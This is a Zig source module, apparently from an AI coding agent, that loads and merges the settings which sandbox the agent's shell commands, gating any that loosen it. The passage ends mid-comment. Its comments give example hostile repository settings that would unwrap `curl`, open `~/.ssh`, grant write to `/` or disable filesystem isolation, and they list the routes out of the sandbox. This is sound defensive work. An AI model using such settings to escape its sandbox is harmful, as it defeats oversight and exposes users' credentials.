//! The documented `sandbox.*` settings.json family, read once and installed
//! for the process.
//!
//! WHY THIS IS NOT IN THE TOML CONFIG. zcode already has a `sandbox` key, and
//! it is a different thing entirely: a single zcode-native PROFILE name
//! (`workspace-write` / `read-only` / `no-network` / `danger-full-access` /
//! `none`, see `core/config_schema.zig`) whose policy is hard-coded in the
//! Seatbelt and bwrap generators in `tools/shell.zig`. The documented
//! settings.json key of the same name is a nested OBJECT that configures the
//! sandbox rather than selecting one of five fixed shapes. Folding the object
//! into the flat TOML `Config` would make one name mean two incompatible
//! things, so the family is read straight out of the settings sources here --
//! the same way `permission_rules.readAdditionalDirectoriesFromSettings`
//! reads `permissions.additionalDirectories`, through
//! `settings_sources.readSource`, which is also what makes
//! `--setting-sources` drop an excluded scope's entries ("Claude Code ignores
//! its `sandbox.filesystem` entries ... when building the sandbox
//! configuration").
//!
//! MERGE SEMANTICS, per the published docs:
//!
//!   * arrays (`excludedCommands`, every `filesystem` list, the
//!     `credentials.envVars` deny entries) are UNIONED across every scope the
//!     session loads -- "Claude Code merges them, combining the paths rather
//!     than replacing one scope's array with another's", and for credentials
//!     "any scope can add one, but no scope can remove one that another scope
//!     added";
//!   * `enabled` and `autoAllowBashIfSandboxed` are scalars and follow the
//!     ordinary last-wins chain (`settings_sources.sourceOrder`);
//!   * `allowUnsandboxedCommands` is RESTRICTIVE-WINS: "a `false` in your user
//!     settings, `--settings`, or managed settings holds even when a project's
//!     settings set `true`". One `false` anywhere therefore decides it, which
//!     is both the documented direction and the fail-closed one.
//!
//! WHICH SCOPES MAY GRANT. Half of this family RESTRICTS the sandbox
//! (`filesystem.denyRead`/`denyWrite`, `credentials.*`, an
//! `allowUnsandboxedCommands: false`, an `enabled: true`) and half of it
//! GRANTS -- it switches the OS sandbox off for the whole session
//! (`enabled: false`), takes one command out of it (`excludedCommands`),
//! re-opens a path inside the `(deny default)` Seatbelt profile
//! (`filesystem.allowRead`/`allowWrite`) or removes the prompt in front of a
//! Bash call (`autoAllowBashIfSandboxed`). Note that `enabled` is a grant in
//! ONE direction only: `true` restricts, `false` grants.
//!
//! The threat model is `untrusted-01`, the one `config_parse.zig` spells out:
//! `git clone` + `zcode run`, where `<cwd>/.claude/settings.json` ships inside
//! the clone and every key it can reach is attacker input executed with the
//! user's credentials. A repo-supplied `excludedCommands: ["curl *"]` would
//! run a model-chosen `curl` with no Seatbelt wrapper at all, and a
//! repo-supplied `allowRead: ["~/.ssh"]` emits its `(allow file-read* ...)`
//! last and opens the user's keys -- neither of which any higher scope could
//! take back, because array entries are UNIONED.
//!
//! So the GRANTING keys are gated on the trust store for the two
//! repo-supplied scopes (`.project`, `.local`) -- `workspace_trust
//! .repoGrantsAllowed`, in every kind of run. The implicit `-p` grant that
//! lets a project's settings-file HOOKS run headless does not extend here:
//! the documented trust table marks these keys "Not used" before trust, and
//! the implicit grant let a cloned `allowWrite: ["/"]` widen a `-p` run's
//! sandbox to the whole disk (POLICY-01). The RESTRICTING keys are read from every scope: a
//! cloned repo narrowing its own sandbox is not an attack. `.policy`, `.flag`
//! and `.user` are the operator's own files and are never gated.
//!
//! `managed_locked` is the second lock on the same door: when an admin locked
//! the `sandbox` key through managed settings, `excludesCommand` and
//! `filesystemDisabled()` both refuse outright, whatever scope the entry came
//! from. `resolveBashSandboxProfile` and `sandboxDisableGate` already honour
//! that lock for `dangerouslyDisableSandbox`, and those two keys are the
//! remaining routes out of the isolation: `excludedCommands` out of the
//! sandbox altogether, `filesystem.disabled` out of its filesystem half.
//! Every route out of the sandbox is gated on the lock, with no exceptions --
//! one left open makes the lock bypassable by a settings file. That includes
//! the WIDENING entries, which the lock used to leave alone: under it a
//! `filesystem.allowRead` / `allowWrite` entry counts only when it came from
//! the administrator-owned managed settings file, so a user's
//! `{"sandbox":{"filesystem":{"allowWrite":["/"]}}}` (or the same through
//! `--settings`) can no longer hand every Bash child write access to the
//! whole disk (POLICY-04). `applyManagedFilter` drops them when the lock is
//! installed. The working-directory routes (`--add-dir`,
//! `permissions.additionalDirectories`, `/add-dir`) are refused by the same
//! lock at their own seams; `core/managed_lock.zig` is the one judge.
//!
//! `admin_required` is the THIRD lock, and the only one that is not binary
//! across the whole family: it drops the loosening entries a REPOSITORY
//! supplied while leaving the identical entry in the operator's own files
//! alone. It is set when `allowUnsandboxedCommands: false` arrives from
//! managed settings or `--settings` (or a managed
//! `network.allowManagedDomainsOnly: true`), which is why
//! `excluded_commands` carries each entry's scope -- see `ExcludedCommand`.
//!
//! `protected_write_paths` is the one member of this struct that no settings
//! file writes. It is the OS sandbox's protected-path list, computed by
//! `core/sandbox_protected.zig` from the workspace and the config homes, and
//! it is carried here only because the two backends already receive a
//! `Policy` and nothing else.
//!
//! `enabled: false` is the newest such route out -- it removes the wrapper
//! from every Bash child at once -- and the lock that holds it is the TRUST
//! verdict above, not `managed_locked`. The managed lock pins the TOML
//! `sandbox` PROFILE, and an admin who writes that profile has set
//! `Config.sandbox_explicit`, which arrives here as
//! `native_profile_explicit`; `shellIsolationRequested` ORs the two, so an
//! administered profile keeps isolation on whatever `enabled` says and the
//! lock needs no second reading of this key.
//!
//! WHAT THIS MODULE DOES NOT DO. It holds no policy of its own: it parses,
//! normalises and orders. `tools/shell.zig` turns the filesystem entries into
//! Seatbelt/bwrap syntax -- including `filesystem.disabled`, where it opens
//! the filesystem, keeps the network namespace and emits no entry but the
//! `credentials.files` denies -- and the env-var denies into a child
//! environment, while `agent_tools.zig` reads `auto_allow_bash` and
//! `allow_unsandboxed_commands` when it decides a Bash call.
//! `sandbox.network` is deliberately absent -- it describes a TLS-terminating
//! proxy zcode does not have.
//!
//! The `mask` credential MODE is not absent, and no longer collapses into
//! `deny`. The two halves of masking are separable: withholding the real
//! value from the command is this family's job and zcode does it, while
//! putting the value back on an outbound request is the proxy's, and the docs
//! say what happens when there is no TLS termination to do that with -- "the
//! command still sees only the sentinel, but the sentinel reaches the server
//! unchanged and authentication fails". A masked variable therefore arrives
//! SET to `core/credential_sentinel.zig`'s per-session placeholder, where a
//! denied one arrives unset; `tools/shell.zig` is where that distinction is
//! spent on a child environment. `credentials.files` keeps the old
//! treatment, which is also the documented one: "For files on macOS, Claude
//! Code blocks the file instead of masking it", and zcode builds no sentinel
//! file copy on any platform, so a `mask` on a FILE still falls back to
//! `deny` the way the docs say an unmaskable entry does.

const std = @import("std");
const rt = @import("zcode_runtime");
const settings_sources = @import("settings_sources.zig");
const permission_rules = @import("permission_rules.zig");
const bash_ast = @import("bash_ast.zig");
const env_mod = @import("env.zig");
const workspace_trust = @import("workspace_trust.zig");
const sandbox_protected = @import("sandbox_protected.zig");

/// One normalised `sandbox.filesystem` entry.
///
/// `path` is absolute (`~` expanded, a relative entry resolved against the
/// workspace) and carries no trailing separator. `is_pattern` is set when the
/// entry contains a `*` or `?`, which the two backends can express very
/// differently -- see `Policy.filesystem`.
pub const FsEntry = struct {
    pub const Kind = enum { deny_read, allow_read, deny_write, allow_write };

    kind: Kind,
    path: []const u8,
    is_pattern: bool,
    /// Did this entry come from `sandbox.credentials.files` rather than from
    /// `sandbox.filesystem`? Both land in the same list because both are
    /// enforced as a read deny, but their LIFETIME differs:
    /// `filesystem.disabled` makes the `sandbox.filesystem` entries stop
    /// applying, and `credentials.files` is a restricting key honoured from
    /// every scope that survives it. Without this tag the two provenances are
    /// indistinguishable and a backend honouring the key drops the credential
    /// denies with them.
    is_credential: bool = false,
    /// Did this entry come from the ADMINISTRATOR-OWNED managed settings file
    /// (`settings_sources.policySourceIsAdminOwned`)? Under a managed
    /// `sandbox` lock that is the only provenance whose allow entries stay.
    from_managed: bool = false,

    pub fn isDeny(self: FsEntry) bool {
        return self.kind == .deny_read or self.kind == .deny_write;
    }

    pub fn isRead(self: FsEntry) bool {
        return self.kind == .deny_read or self.kind == .allow_read;
    }
};

/// One normalised `sandbox.excludedCommands` entry, with the PROVENANCE that
/// decides whether an admin-required sandbox still honours it.
///
/// sandboxing.md, "Repository settings under an admin-required sandbox": while
/// the sandbox is admin-required Claude Code "ignores these settings in a
/// repository's `.claude/settings.json` and `.claude/settings.local.json`",
/// and for `excludedCommands` what it ignores is "Every entry". The same
/// entry in a developer's own `~/.claude/settings.json` keeps working -- "the
/// settings in the table still apply from `~/.claude/settings.json` or
/// `--settings`" -- so the list cannot be a bare `[][]const u8`: without the
/// scope there is nothing left to discriminate on, and the only two choices
/// are to keep every exclusion (the hole) or drop every one (breaking the
/// developer's own file).
pub const ExcludedCommand = struct {
    /// The entry text: "the same syntax as the content of a `Bash(...)`
    /// permission rule".
    pattern: []const u8,
    /// Did it come from a file a `git clone` brings with it (`.project` /
    /// `.local`)? `isRepoSupplied` is the single definition.
    repo_supplied: bool,
};

/// The whole `sandbox.*` family for one session. A zero value is "nothing
/// configured", which is what every caller gets before `install` runs and in
/// a test that never installs one.
pub const Policy = struct {
    /// `sandbox.enabled`, verbatim: "The sandbox is off by default. To turn
    /// it on, run `/sandbox` in a session ... or set `sandbox.enabled` to
    /// `true` in a settings file such as `~/.claude/settings.json`."
    ///
    /// This key TURNS ISOLATION ON. It used to only gate the two keys that
    /// mean something "while the sandbox is running"
    /// (`autoAllowBashIfSandboxed` and `excludedCommands`) while zcode wrapped
    /// every Bash child in Seatbelt/bwrap regardless -- a documented-versus-
    /// actual divergence with a visible cost, not just a cosmetic one. The
    /// read-only command set the permission docs promise runs without a
    /// prompt includes `ps aux`, and `/bin/ps` is set-uid root on macOS, which
    /// Seatbelt refuses to exec CATEGORICALLY (`forbidden-exec-sugid`, no
    /// `(allow process-exec)` rule reaches it). So an always-on sandbox made a
    /// documented-allowed command impossible to run at all, with the failure
    /// reported to the model as the command's own.
    ///
    /// Read it through `shellIsolationRequested()`, never directly, for the
    /// same reason `filesystem_disabled` is read through
    /// `filesystemDisabled()`: the answer is "did ANYTHING ask for isolation",
    /// and zcode's own `sandbox` profile is the second thing that can.
    ///
    /// Because the key now turns isolation on, `false` is a GRANT -- the
    /// widest one in the family, since it removes the Seatbelt/bwrap wrapper
    /// from every Bash child at once. `load` therefore routes a repo-supplied
    /// `false` through `scopeMayGrant`, the same way it routes
    /// `filesystem.disabled: true`; a `true` is restrictive and is honoured
    /// from any scope. See the module header's threat model.
    enabled: bool = false,
    /// `sandbox.autoAllowBashIfSandboxed`.
    auto_allow_bash: bool = false,
    /// Did the value of `auto_allow_bash` come from the administrator-owned
    /// managed settings file? It removes the prompt in front of a Bash call,
    /// which under a managed `strict`/`manual` approval lock only the managed
    /// tier may do (`installManagedPosture`).
    auto_allow_bash_managed: bool = false,
    /// `sandbox.allowUnsandboxedCommands`. False means "Claude Code ignores
    /// the `dangerouslyDisableSandbox` parameter".
    allow_unsandboxed_commands: bool = true,
    /// Is the sandbox ADMIN-REQUIRED -- i.e. did the `false` above (or a
    /// managed `network.allowManagedDomainsOnly: true`) come from a scope the
    /// repository cannot write?
    ///
    /// sandboxing.md, "Repository settings under an admin-required sandbox":
    /// "The sandbox is admin-required while one of these settings is in
    /// effect: `allowUnsandboxedCommands` set to `false` in managed settings,
    /// or with the `--settings` flag unless managed settings set it to `true`
    /// [or] `allowManagedDomainsOnly` set to `true` in managed settings."
    ///
    /// WHY THE PROVENANCE AND NOT THE VALUE. `allow_unsandboxed_commands` is
    /// restrictive-wins, so a `false` in a cloned repository's own
    /// `.claude/settings.json` sets it too -- and reading THAT as
    /// "admin-required" would let an untrusted file decide which of its own
    /// entries the session ignores. Only `.policy` (managed settings) and
    /// `.flag` (`--settings`) can make the sandbox admin-required, and a
    /// `true` in managed settings takes the `--flag` trigger back, which is
    /// the one exception the sentence spells out.
    ///
    /// A developer's own `~/.claude/settings.json` is deliberately NOT a
    /// trigger: the same page lists `~/.claude/settings.json` among the scopes
    /// an admin-required sandbox keeps taking loosening settings FROM, so
    /// reading it as a trigger would make the key self-cancelling.
    admin_required: bool = false,
    /// `sandbox.excludedCommands`, verbatim: each entry "uses the same syntax
    /// as the content of a `Bash(...)` permission rule". Carries each entry's
    /// scope; see `ExcludedCommand`.
    excluded_commands: []const ExcludedCommand = &.{},
    /// Every `sandbox.filesystem` entry plus the `credentials.files` denies
    /// (those carry `is_credential`, because they outlive
    /// `filesystem.disabled` and the `sandbox.filesystem` entries do not),
    /// ordered BROADEST FIRST so a backend can emit them in order and let the
    /// narrower rule win: "when read rules overlap, the rule with the narrower
    /// path applies", in both directions (a narrow allow re-opens part of a
    /// denied region, and a narrow deny holds inside a wider allow).
    filesystem: []const FsEntry = &.{},
    /// The sandbox's PROTECTED PATHS for this session: absolute paths a
    /// sandboxed command may not write to even when the configured policy
    /// grants the directory they sit in. `core/sandbox_protected.zig` holds
    /// the list, its provenance and the reasoning; this field only carries it
    /// to the two backends.
    ///
    /// NOT part of `sandbox.filesystem` and deliberately a separate field
    /// rather than more `FsEntry` values. `filesystem` is sorted broadest
    /// first and emitted in order so the NARROWER rule wins, and these denies
    /// have to win over a narrower configured allow -- "If you add an
    /// `allowWrite` entry or an `Edit` allow rule that covers one of these
    /// paths, the protection still applies." Sorting them into the same list
    /// would put a configured `allowWrite:
    /// ["<workdir>/.claude/settings.json"]` after the `.claude/settings.json`
    /// deny and re-open it. They are therefore emitted LAST, after the whole
    /// list, by both backends.
    ///
    /// Shares the LIFETIME of the `sandbox.filesystem` entries rather than
    /// that of the `credentials.files` denies: "To turn the protection off,
    /// set `filesystem.disabled`, which also turns off the rest of filesystem
    /// isolation."
    ///
    /// Derived from the workspace and the config homes rather than read from a
    /// settings file, so `isEmpty` ignores it -- a session with no `sandbox`
    /// key at all still has protected paths, and counting them would make
    /// "nothing configured" permanently false.
    ///
    /// A FLOOR, not the whole deny set. This is collected once, by `load`,
    /// from the launch working directory, and a session's writable roots move
    /// after that: `EnterWorktree` repoints the working directory at a
    /// worktree, and `--add-dir` /`permissions.additionalDirectories` roots
    /// are granted write beside it. The backends therefore ADD the groups
    /// anchored on the roots they are actually granting, per command --
    /// `tools/shell.zig`'s `protectedWritePathsForCall`. What stays here is
    /// the part no root implies, above all the config homes.
    protected_write_paths: []const []const u8 = &.{},
    /// `sandbox.filesystem.disabled`, verbatim: "Skip filesystem isolation
    /// while keeping network isolation. Sandboxed commands get unrestricted
    /// read and write access to the host filesystem", and "true: Claude Code
    /// skips filesystem isolation and keeps network isolation".
    ///
    /// The one key in this family whose job is to make the REST of
    /// `sandbox.filesystem` stop applying, which is why it is a flag here
    /// rather than another `FsEntry`: read as one more allow-list entry it
    /// would behave backwards, leaving every `denyRead` beside it in force.
    ///
    /// Not the same thing as `excludedCommands`. That takes a command out of
    /// the sandbox entirely (`buildDirectPlan`: no profile, no namespace, no
    /// proxy); this one keeps the sandbox and the network isolation it
    /// carries, and only stops confining the filesystem. The backends in
    /// `tools/shell.zig` are where that distinction is spent.
    ///
    /// Pure GRANT, so `load` puts it behind the same `scopeMayGrant` verdict
    /// the `allowRead`/`allowWrite` entries sit behind: a `.claude/settings
    /// .json` that arrived with a `git clone` must not be able to switch
    /// filesystem isolation off.
    ///
    /// READ IT THROUGH `filesystemDisabled()`, never directly: the managed
    /// lock has to be applied on top, and it is not known while `load` runs.
    /// This field is only what the settings files asked for.
    filesystem_disabled: bool = false,
    /// The names a `sandbox.credentials.envVars` DENY entry withholds from a
    /// sandboxed command: "environment variables are unset before each
    /// sandboxed command runs".
    denied_env_vars: []const []const u8 = &.{},
    /// The names a `sandbox.credentials.envVars` MASK entry replaces: "To
    /// mask an environment variable, set `"mode": "mask"` on its
    /// `credentials.envVars` entry. The command and anything it logs never
    /// hold the real credential."
    ///
    /// Disjoint from `denied_env_vars` by construction, because "When the
    /// same variable is listed with `deny` in any scope, `deny` takes
    /// precedence" -- `load` filters this list against that one once both are
    /// complete, so no consumer has to remember the rule.
    masked_env_vars: []const []const u8 = &.{},
    /// Did an admin lock the `sandbox` key through managed settings? Not part
    /// of the settings family -- installed separately by
    /// `installManagedLock`, because it comes from the TOML `Config`, which is
    /// loaded after this family is. Read by `excludesCommand`, which takes a
    /// command out of the sandbox entirely, and by `filesystemDisabled()`,
    /// which takes it out of filesystem confinement -- the two keys in this
    /// family that are routes out of the isolation the lock exists to pin.
    managed_locked: bool = false,
    /// Did the operator explicitly choose zcode's OWN `sandbox` PROFILE -- the
    /// flat TOML key / `--sandbox` flag this module's header contrasts with
    /// the settings.json object of the same name?
    ///
    /// Not part of the documented family, and installed separately by
    /// `installNativeProfileExplicit` for exactly the reason `managed_locked`
    /// is: it comes from the TOML `Config`, which `main` loads after this
    /// family.
    ///
    /// It exists so that making the sandbox opt-in (`enabled`, above) changes
    /// only the DEFAULT and never an operator's own decision. `sandbox =
    /// "read-only"` in `config.toml`, or `--sandbox no-network` on the command
    /// line, is a person asking for Bash to be confined; the documented
    /// default being "off" is nobody asking. Without this field the two are
    /// indistinguishable and the change would quietly drop write confinement
    /// from every session that had asked for it by name.
    ///
    /// Only the zcode-native key sets it, and the key is a
    /// `isRestrictedWorkspaceKey` one, so a `config.toml` that arrived with a
    /// `git clone` cannot reach it in either direction.
    native_profile_explicit: bool = false,

    /// Is anything configured at all? Lets a hot path skip the whole family.
    pub fn isEmpty(self: Policy) bool {
        return !self.enabled and !self.auto_allow_bash and
            self.allow_unsandboxed_commands and
            self.excluded_commands.len == 0 and
            self.filesystem.len == 0 and
            !self.filesystem_disabled and
            self.denied_env_vars.len == 0 and
            self.masked_env_vars.len == 0;
    }

    /// Does `sandbox.filesystem.disabled` really switch filesystem
    /// confinement off for this session?
    ///
    /// The field on its own is only what the settings files asked for. A
    /// managed lock on the `sandbox` key refuses the key outright, exactly
    /// the way `excludesCommand` refuses every exclusion and
    /// `resolveBashSandboxProfile` / `sandboxDisableGate` ignore
    /// `dangerouslyDisableSandbox`: an admin who pinned the profile pinned
    /// the isolation, and this key is the second route out of the FILESYSTEM
    /// half of it. Leaving it ungated would make the lock bypassable by any
    /// non-managed settings file -- a `~/.claude/settings.json` carrying
    /// `{"sandbox":{"filesystem":{"disabled":true}}}` would hand every
    /// sandboxed Bash child read-write access to the whole host while an
    /// `excludedCommands` entry in the same file was still refused.
    ///
    /// Spent at READ time rather than during `load`, because
    /// `installManagedLock` runs after the settings family is loaded (the
    /// lock comes from the TOML `Config`), so there is nothing to consult yet
    /// while the key is being parsed.
    pub fn filesystemDisabled(self: Policy) bool {
        return self.filesystem_disabled and !self.managed_locked;
    }

    /// Does a `sandbox.credentials.envVars` DENY entry unset `name`?
    pub fn deniesEnvVar(self: Policy, name: []const u8) bool {
        for (self.denied_env_vars) |denied| {
            if (std.mem.eql(u8, denied, name)) return true;
        }
        return false;
    }

    /// Does a `sandbox.credentials.envVars` MASK entry replace `name`'s value
    /// with the session sentinel?
    pub fn masksEnvVar(self: Policy, name: []const u8) bool {
        for (self.masked_env_vars) |masked| {
            if (std.mem.eql(u8, masked, name)) return true;
        }
        return false;
    }

    /// Does `sandbox.credentials.envVars` keep the real value of `name` away
    /// from a sandboxed command, by either route? The question every consumer
    /// that only cares about the SECRET -- rather than about what the child
    /// sees in its place -- should ask.
    pub fn withholdsEnvVar(self: Policy, name: []const u8) bool {
        return self.deniesEnvVar(name) or self.masksEnvVar(name);
    }

    /// Does an `excludedCommands` entry take `command` out of the sandbox?
    ///
    /// Three documented constraints, and all three are fail-closed:
    ///
    ///   * the entry syntax is a `Bash(...)` rule body, matched the way an
    ///     ALLOW rule's content is matched (`permission_rules
    ///     .allowRuleContentMatchesCommand`) -- an exclusion is a GRANT, so it
    ///     must refuse a command that can smuggle a second one past the
    ///     leading-token anchor, and it must not pick up the deny-side
    ///     wrapper normalisation that would widen it;
    ///   * "every command in the call has to match": a compound command is
    ///     split into its segments and each one must match some entry, so
    ///     `npm ci && docker compose build` stays sandboxed unless an entry
    ///     covers `npm ci` too;
    ///   * a command whose structure will not parse, or that opens a subshell
    ///     or command group, is never excluded.
    ///
    /// `enabled` is required: the key names commands to run "outside the
    /// sandbox", which is only meaningful while the sandbox is configured on.
    ///
    /// A managed lock on the `sandbox` key refuses every exclusion. An admin
    /// who pinned the profile pinned the isolation, and this key is the only
    /// route out of it that is not `dangerouslyDisableSandbox` -- which
    /// `resolveBashSandboxProfile` and `sandboxDisableGate` both already
    /// refuse under the same lock. Leaving this one open would make the lock
    /// bypassable by a settings file.
    pub fn excludesCommand(self: Policy, allocator: std.mem.Allocator, command: []const u8) bool {
        if (self.managed_locked) return false;
        if (!self.enabled) return false;
        if (self.excluded_commands.len == 0) return false;

        const trimmed = std.mem.trim(u8, command, " \t\r\n");
        if (trimmed.len == 0) return false;

        var analysis = bash_ast.analyze(allocator, trimmed) catch return false;
        defer analysis.deinit(allocator);
        if (analysis.parse_aborted) return false;
        if (analysis.structure.has_subshell or analysis.structure.has_command_group) return false;

        var matched_any = false;
        for (analysis.structure.segments) |segment| {
            const seg = std.mem.trim(u8, segment, " \t\r\n");
            if (seg.len == 0) continue;
            if (!self.excludesSegment(seg)) return false;
            matched_any = true;
        }
        return matched_any;
    }

    fn excludesSegment(self: Policy, segment: []const u8) bool {
        for (self.excluded_commands) |entry| {
            // "While the sandbox is admin-required, Claude Code ... ignores
            // these settings in a repository's `.claude/settings.json` and
            // `.claude/settings.local.json`: `excludedCommands` ... Every
            // entry." Dropped here rather than during `load` so the policy
            // keeps a record of what the repository asked for -- `/sandbox`
            // and the diagnostics can still say the entry exists and is being
            // ignored, which "it silently vanished" cannot.
            if (self.admin_required and entry.repo_supplied) continue;
            if (permission_rules.allowRuleContentMatchesCommand(segment, entry.pattern)) return true;
        }
        return false;
    }
};

/// A loaded policy and the arena its strings live in.
pub const Loaded = struct {
    arena: std.heap.ArenaAllocator,
    policy: Policy,

    pub fn deinit(self: *Loaded) void {
        self.arena.deinit();
    }
};

// ------------------------------------------------------------------ loading

/// The scopes an array entry may come from. Same list
/// `readAdditionalDirectoriesFromSettings` walks, and every read goes through
/// `settings_sources.readSource`, so a scope `--setting-sources` excluded
/// contributes nothing.
const array_sources = [_]settings_sources.Source{ .policy, .flag, .user, .project, .local };

/// Is this scope a file the REPOSITORY supplies -- i.e. one a `git clone`
/// brings with it?
///
/// `.project` is `<cwd>/.claude/settings.json` and `.local` is
/// `<cwd>/.claude/settings.local.json`; both live inside the working tree.
/// `.policy` (managed settings), `.flag` (`--settings`) and `.user`
/// (`~/.claude/settings.json`) are the operator's own.
fn isRepoSupplied(source: settings_sources.Source) bool {
    return switch (source) {
        .project, .local => true,
        else => false,
    };
}

/// May this scope contribute a key that GRANTS the sandbox something -- an
/// `enabled: false`, an `excludedCommands` entry, a
/// `filesystem.allowRead`/`allowWrite` entry, a `filesystem.disabled: true`
/// or an `autoAllowBashIfSandboxed: true`?
///
/// Non-repo scopes: always. Repo-supplied scopes: only in a working tree
/// workspace trust covers, which is the same gate `security.zig` puts in front
/// of a settings.json hook. See the module comment for the threat model.
///
/// The restricting half of the family is NOT routed through here: a cloned
/// repo tightening its own sandbox is not an attack, and dropping its denies
/// because the tree is untrusted would fail open.
fn scopeMayGrant(gpa: std.mem.Allocator, cwd: []const u8, source: settings_sources.Source) bool {
    if (!isRepoSupplied(source)) return true;
    return workspace_trust.repoGrantsAllowed(gpa, cwd);
}

/// Is `source` the administrator-owned managed settings file?
fn isAdminManaged(source: settings_sources.Source) bool {
    return source == .policy and settings_sources.policySourceIsAdminOwned();
}

/// Read and normalise the whole family. A source with no `sandbox` key, or an
/// unreadable one, contributes nothing rather than failing the load.
pub fn load(gpa: std.mem.Allocator, cwd: []const u8, flag_path: ?[]const u8) !Loaded {
    var arena_state = std.heap.ArenaAllocator.init(gpa);
    errdefer arena_state.deinit();
    const arena = arena_state.allocator();

    var policy: Policy = .{};

    // The three facts that decide `admin_required`. They are PROVENANCES, not
    // values: `allow_unsandboxed_commands` below is restrictive-wins and a
    // repository's own file can set it, so the value alone cannot say whether
    // an admin asked for the lock. See `Policy.admin_required`.
    var unsandboxed_false_from_policy = false;
    var unsandboxed_true_from_policy = false;
    var unsandboxed_false_from_flag = false;
    var managed_domains_only = false;

    // Scalars: last-wins down `sourceOrder`, except `allowUnsandboxedCommands`
    // where one `false` anywhere decides it.
    for (settings_sources.sourceOrder()) |source| {
        var parsed = (settings_sources.readSource(gpa, cwd, source, flag_path) catch null) orelse continue;
        defer parsed.deinit();
        const sandbox = settings_sources.getObject(parsed.value, "sandbox") orelse continue;
        // `enabled` TURNS ISOLATION ON, so `false` is the widest GRANT in the
        // family and needs the same gate `filesystem.disabled: true` sits
        // behind -- wider, in fact: `disabled` opens the filesystem half of
        // the sandbox and this removes the Seatbelt/bwrap wrapper from every
        // Bash child in the session, which is `excludedCommands` applied to
        // all commands at once.
        //
        // While the key only gated the two settings that mean something
        // "while the sandbox is running" it was the other way round and this
        // read was rightly ungated. It is not any more: the operator opts in
        // once in `~/.claude/settings.json` without naming a profile, a
        // cloned repository ships `.claude/settings.json` with `enabled:
        // false`, and read last-wins down `sourceOrder()` (which puts
        // `.project`/`.local` after `.user`) that file would decide -- every
        // Bash child unwrapped, and the "no exceptions" lock this module's
        // header claims for itself bypassed by a settings file.
        //
        // `true` is the restrictive direction and is honoured from anywhere:
        // a cloned repo asking for its own commands to be confined is not an
        // attack, and refusing it would fail open.
        if (settings_sources.getBool(sandbox, "enabled")) |v| {
            if (v or scopeMayGrant(gpa, cwd, source)) policy.enabled = v;
        }
        // `autoAllowBashIfSandboxed` removes the permission prompt in front of
        // a Bash call, so a repo-supplied `true` needs trust. A `false` is
        // restrictive and is honoured from anywhere.
        if (settings_sources.getBool(sandbox, "autoAllowBashIfSandboxed")) |v| {
            if (!v or scopeMayGrant(gpa, cwd, source)) {
                policy.auto_allow_bash = v;
                policy.auto_allow_bash_managed = isAdminManaged(source);
            }
        }
        if (settings_sources.getBool(sandbox, "allowUnsandboxedCommands")) |v| {
            if (!v) policy.allow_unsandboxed_commands = false;
            switch (source) {
                .policy => if (v) {
                    unsandboxed_true_from_policy = true;
                } else {
                    unsandboxed_false_from_policy = true;
                },
                .flag => if (!v) {
                    unsandboxed_false_from_flag = true;
                },
                else => {},
            }
        }
        // The second documented admin-required trigger:
        // "`allowManagedDomainsOnly` set to `true` in managed settings."
        //
        // `sandbox.network` is otherwise absent from zcode on purpose -- the
        // module header says why, it describes a TLS-terminating proxy zcode
        // does not have -- but this one key is read anyway, for its SIDE
        // EFFECT rather than its own meaning: it is half of the published
        // definition of an admin-required sandbox, and an admin who set it
        // asked for a repository's loosening entries to stop applying. Reading
        // only the other trigger would make the lock depend on which of the
        // two spellings the admin happened to use.
        if (source == .policy) {
            if (settings_sources.getObject(sandbox, "network")) |net| {
                if (settings_sources.getBool(net, "allowManagedDomainsOnly")) |v| {
                    if (v) managed_domains_only = true;
                }
            }
        }
        // `sandbox.filesystem.disabled` is a SCALAR, so it is read here --
        // on `sourceOrder()`, where managed policy is last and therefore
        // wins -- and not in the array loop below, whose own order is
        // reversed (`local` last) because it UNIONS entries rather than
        // overwriting a value. Reading it there would have let a project
        // file override an admin's `disabled: false`.
        //
        // It is a pure GRANT (it makes the rest of `sandbox.filesystem`
        // stop applying), so a repo-supplied `true` needs trust, exactly
        // like `autoAllowBashIfSandboxed` above and the `allowRead`/
        // `allowWrite` entries below -- and for the sharper version of the
        // same reason: a cloned `allowRead: ["~/.ssh"]` opens one directory,
        // a cloned `disabled: true` opens the whole host. A `false` is the
        // restrictive answer and is honoured from anywhere.
        if (settings_sources.getObject(sandbox, "filesystem")) |fs| {
            if (settings_sources.getBool(fs, "disabled")) |v| {
                if (!v or scopeMayGrant(gpa, cwd, source)) policy.filesystem_disabled = v;
            }
        }
    }

    // "... set to `false` in managed settings, or with the `--settings` flag
    // unless managed settings set it to `true`" -- the `unless` clause is why
    // the managed `true` is tracked separately rather than folded into
    // `allow_unsandboxed_commands`: that field is restrictive-wins, so a
    // managed `true` leaves no trace in it at all once any other scope said
    // `false`.
    policy.admin_required = managed_domains_only or
        unsandboxed_false_from_policy or
        (unsandboxed_false_from_flag and !unsandboxed_true_from_policy);

    var excluded: std.ArrayList(ExcludedCommand) = .empty;
    var entries: std.ArrayList(FsEntry) = .empty;
    var denied_env: std.ArrayList([]const u8) = .empty;
    var masked_env: std.ArrayList([]const u8) = .empty;

    const home = env_mod.getenv("HOME");

    for (array_sources) |source| {
        var parsed = (settings_sources.readSource(gpa, cwd, source, flag_path) catch null) orelse continue;
        defer parsed.deinit();
        const sandbox = settings_sources.getObject(parsed.value, "sandbox") orelse continue;

        // One verdict per scope, so an untrusted project file drops exactly
        // its granting entries and keeps its denying ones.
        const may_grant = scopeMayGrant(gpa, cwd, source);
        const from_managed = isAdminManaged(source);

        // `excludedCommands` is pure grant -- a matching command gets
        // `buildDirectPlan`: no Seatbelt profile, no bwrap mounts, no
        // filesystem policy at all.
        if (may_grant) {
            if (settings_sources.getArray(sandbox, "excludedCommands")) |arr| {
                for (arr) |item| {
                    const text = trimmedString(item) orelse continue;
                    try excluded.append(arena, .{
                        .pattern = try arena.dupe(u8, text),
                        .repo_supplied = isRepoSupplied(source),
                    });
                }
            }
        }

        if (settings_sources.getObject(sandbox, "filesystem")) |fs| {
            const lists = [_]struct { key: []const u8, kind: FsEntry.Kind }{
                .{ .key = "denyRead", .kind = .deny_read },
                .{ .key = "allowRead", .kind = .allow_read },
                .{ .key = "denyWrite", .kind = .deny_write },
                .{ .key = "allowWrite", .kind = .allow_write },
            };
            for (lists) |list| {
                // The base Seatbelt profile is `(deny default)` and the policy
                // is emitted LAST, so an `allowRead` entry re-opens its
                // subpath to a sandboxed command. From an untrusted tree that
                // is `allowRead: ["~/.ssh"]`.
                if (!may_grant and (list.kind == .allow_read or list.kind == .allow_write)) continue;
                // "While the sandbox is admin-required, Claude Code ...
                // ignores these settings in a repository's
